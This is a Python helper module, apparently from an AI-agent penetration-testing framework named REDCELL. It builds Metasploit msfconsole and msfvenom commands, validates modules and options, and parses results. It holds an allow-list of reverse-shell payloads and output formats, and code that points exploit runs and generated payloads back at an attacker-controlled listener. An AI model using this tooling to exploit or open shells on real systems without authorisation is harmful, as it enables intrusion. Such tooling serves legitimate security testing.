"""Build controlled Metasploit invocations (msfconsole batch mode) and parse the
module search table. Same execution posture as run_command (the agent can already
run msfconsole); this just gives it a structured search and run surface."""

from __future__ import annotations

import re
import shlex

_MODULE_RE = re.compile(r"\b((?:exploit|auxiliary|post|payload|encoder|nop|evasion)/[\w/\-.]+)")
_MODULE_OK = re.compile(r"(?:exploit|auxiliary|post|payload|encoder|nop|evasion)(?:/[A-Za-z0-9_-]+)+")
_OPTION_NAME_OK = re.compile(r"[A-Za-z][A-Za-z0-9_:.-]*")
_CONSOLE_UNSAFE = re.compile(r"[;\x00-\x1f\x7f]")
_CONSOLE_PLAIN = re.compile(r"[A-Za-z0-9_./:@%+=,-]+")
_CONSOLE_FLAG = re.compile(r"--?[A-Za-z][A-Za-z-]*")
_TOKEN_OK = re.compile(r"^[A-Za-z0-9][A-Za-z0-9/_.\-]*$")

_MSFVENOM_PAYLOADS = frozenset({
    "linux/x86/shell_reverse_tcp",
    "linux/x64/shell_reverse_tcp",
    "linux/aarch64/shell_reverse_tcp",
    "linux/armle/shell_reverse_tcp",
    "linux/mipsle/shell_reverse_tcp",
    "windows/shell_reverse_tcp",
    "windows/x64/shell_reverse_tcp",
    "php/reverse_php",
    "python/shell_reverse_tcp",
    "python/shell_reverse_tcp_ssl",
    "java/jsp_shell_reverse_tcp",
    "java/shell_reverse_tcp",
    "cmd/unix/reverse_bash",
    "cmd/unix/reverse_netcat",
    "cmd/unix/reverse_netcat_gaping",
    "cmd/unix/reverse_python",
    "cmd/unix/reverse_perl",
    "cmd/unix/reverse_awk",
    "cmd/windows/reverse_powershell",
    "generic/shell_reverse_tcp",
})

_MSFVENOM_FORMATS = frozenset({
    "elf", "elf-so", "exe", "exe-service", "dll", "macho", "raw", "hex",
    "php", "war", "jsp", "asp", "aspx", "jar", "py", "python", "sh", "bash",
    "ps1", "psh", "vbs", "vba",
})

_FORMAT_EXT = {
    "elf": "elf", "elf-so": "so", "exe": "exe", "exe-service": "exe", "dll": "dll",
    "macho": "macho", "raw": "bin", "hex": "hex", "php": "php", "war": "war",
    "jsp": "jsp", "asp": "asp", "aspx": "aspx", "jar": "jar", "py": "py",
    "python": "py", "sh": "sh", "bash": "sh", "ps1": "ps1", "psh": "ps1",
    "vbs": "vbs", "vba": "vba",
}

_PAYLOAD_SENTINEL = "REDCELL_PAYLOAD_META"
_SHA256_RE = re.compile(r"\b([0-9a-f]{64})\b")


def _console_arg(value: str, what: str) -> str:
    """One msfconsole argument. Raises ValueError for characters that can end the console command:
    some msfconsole versions split on a semicolon even inside quotes, so it cannot be escaped."""
    if _CONSOLE_UNSAFE.search(value):
        raise ValueError(f"{what} cannot contain a semicolon, a line break or a control character")
    if _CONSOLE_PLAIN.fullmatch(value):
        return value
    escaped = value.replace("\\", "\\\\").replace('"', '\\"')
    return f'"{escaped}"'


def build_msf_search(query: str) -> str:
    try:
        terms = shlex.split(query)
    except ValueError:
        terms = query.split()
    if any(_CONSOLE_FLAG.fullmatch(t) for t in terms):
        raise ValueError("the search query cannot contain command flags; pass keywords such as 'type:exploit struts'")
    _console_arg(query, "the search query")
    line = " ".join(["search", *(_console_arg(t, "the search query") for t in terms)])
    return f"msfconsole -q -x {shlex.quote(f'{line}; exit')}"


def build_msf_run(module: str, options: dict[str, str] | None = None) -> str:
    """`use <module>; set K V; ...; run; exit`, shell-quoted as one script.
    Raises ValueError when a value cannot be passed to the console safely."""
    if not valid_module(module):
        raise ValueError("invalid module path")
    lines = [f"use {module}"]
    for k, v in (options or {}).items():
        if not _OPTION_NAME_OK.fullmatch(k):
            raise ValueError(f"invalid option name {k[:60]!r}")
        what = f"the value of {k}"
        _console_arg(v, what)
        parts = v.split() if k.upper() in ("RHOST", "RHOSTS") else [v]
        lines.append(" ".join(["set", k, *(_console_arg(p, what) for p in parts)]))
    lines += ["run", "exit"]
    return f"msfconsole -q -x {shlex.quote('; '.join(lines))}"


def build_msf_listener_run(module: str, options: dict[str, str] | None, payload: str,
                           lhost: str, lport: int | str) -> str:
    """A module run wired to a REDCELL listener: reverse-shell payload pointed at
    LHOST/LPORT with DisablePayloadHandler so the callback lands in ListenerManager."""
    merged: dict[str, str] = {}
    for k, v in (options or {}).items():
        if str(k).upper() in ("PAYLOAD", "LHOST", "LPORT", "DISABLEPAYLOADHANDLER"):
            continue
        merged[str(k)] = str(v)
    merged["PAYLOAD"] = payload
    merged["LHOST"] = lhost
    merged["LPORT"] = str(lport)
    merged["DisablePayloadHandler"] = "true"
    return build_msf_run(module, merged)


def default_listener_payload(module: str) -> str:
    """A sane generic reverse-shell payload for a module whose platform the model did not pin."""
    m = (module or "").lower()
    if "windows" in m:
        return "generic/shell_reverse_tcp"
    if "/php/" in m or m.endswith("/php"):
        return "php/reverse_php"
    return "cmd/unix/reverse_bash"


def valid_module(module: str) -> bool:
    """A full module path with its type, which is what the engagement check looks at."""
    return bool(_MODULE_OK.fullmatch(module or ""))


def valid_msf_token(value: str) -> bool:
    """A single msf option token (encoder, arch): strict allow-set of characters, no shell metachars."""
    return bool(value) and bool(_TOKEN_OK.match(value)) and ".." not in value


def reject_run_payload(payload: str) -> str | None:
    """Why a listener-handoff payload is not usable, or None when it is a valid reverse shell."""
    p = (payload or "").strip()
    if not p:
        return "payload is required for the listener handoff"
    if not valid_msf_token(p):
        return "invalid payload path"
    low = p.lower()
    if "meterpreter" in low:
        return ("meterpreter sessions are out of scope for the listener handoff; pass a plain reverse "
                "shell payload such as cmd/unix/reverse_bash, generic/shell_reverse_tcp or "
                "windows/shell_reverse_tcp")
    if "bind" in low:
        return "a bind payload will not call back to the listener; pass a reverse shell payload"
    return None


def reject_msfvenom_payload(payload: str) -> str | None:
    """Why a msfvenom payload is rejected, or None when it is an allow-listed reverse shell."""
    p = (payload or "").strip()
    if not p:
        return "payload is required"
    low = p.lower()
    if "meterpreter" in low:
        return ("meterpreter payloads are out of scope; choose a plain reverse shell payload "
                "(for example cmd/unix/reverse_bash, linux/x64/shell_reverse_tcp or "
                "windows/shell_reverse_tcp)")
    if "bind" in low:
        return ("bind payloads are not supported; this helper wires a reverse shell back to a REDCELL "
                "listener, so choose a reverse payload")
    if p not in _MSFVENOM_PAYLOADS:
        return ("payload is not in the allow-list; choose one of: " + ", ".join(sorted(_MSFVENOM_PAYLOADS)))
    return None


def valid_msfvenom_format(fmt: str) -> bool:
    return (fmt or "").strip() in _MSFVENOM_FORMATS


def payload_output_path(payload: str, fmt: str, port: int | str, directory: str = "/root/payloads") -> tuple[str, str]:
    """A safe in-container path for a generated payload, built only from validated values."""
    ext = _FORMAT_EXT.get(fmt, "bin")
    slug = re.sub(r"[^a-z0-9]+", "_", (payload or "").lower()).strip("_") or "payload"
    name = f"{slug}_{port}.{ext}"
    return name, f"{directory.rstrip('/')}/{name}"


def build_msfvenom_command(payload: str, fmt: str, lhost: str, lport: int | str, out_path: str,
                           encoder: str | None = None, arch: str | None = None) -> str:
    """msfvenom invocation as a shlex-quoted argv (no shell interpolation of inputs), appending a
    sentinel plus sha256sum and byte count so the caller can parse the artifact's hash and size."""
    directory = out_path.rsplit("/", 1)[0] or "/"
    argv = ["msfvenom", "-p", payload, f"LHOST={lhost}", f"LPORT={lport}"]
    if arch:
        argv += ["-a", arch]
    if encoder:
        argv += ["-e", encoder]
    argv += ["-f", fmt, "-o", out_path]
    gen = " ".join(shlex.quote(a) for a in argv)
    meta = (f"echo {_PAYLOAD_SENTINEL} && sha256sum {shlex.quote(out_path)} && "
            f"wc -c < {shlex.quote(out_path)}")
    return f"mkdir -p {shlex.quote(directory)} && {gen} && {meta}"


def parse_msfvenom_meta(output: str) -> tuple[str | None, int | None]:
    """Pull the sha256 and byte size out of a build_msfvenom_command result."""
    lines = (output or "").splitlines()
    idx = -1
    for i, line in enumerate(lines):
        if _PAYLOAD_SENTINEL in line:
            idx = i
    rest = lines[idx + 1:] if idx >= 0 else lines
    sha: str | None = None
    size: int | None = None
    for line in rest:
        stripped = line.strip()
        m = _SHA256_RE.match(stripped)
        if m and sha is None:
            sha = m.group(1)
            continue
        if stripped.isdigit() and size is None:
            size = int(stripped)
    return sha, size


def parse_msf_search(output: str) -> list[str]:
    """Pull module paths out of a `search` result table, order-preserving, deduped."""
    seen: set[str] = set()
    out: list[str] = []
    for line in output.splitlines():
        m = _MODULE_RE.search(line)
        if m and m.group(1) not in seen:
            seen.add(m.group(1))
            out.append(m.group(1))
    return out
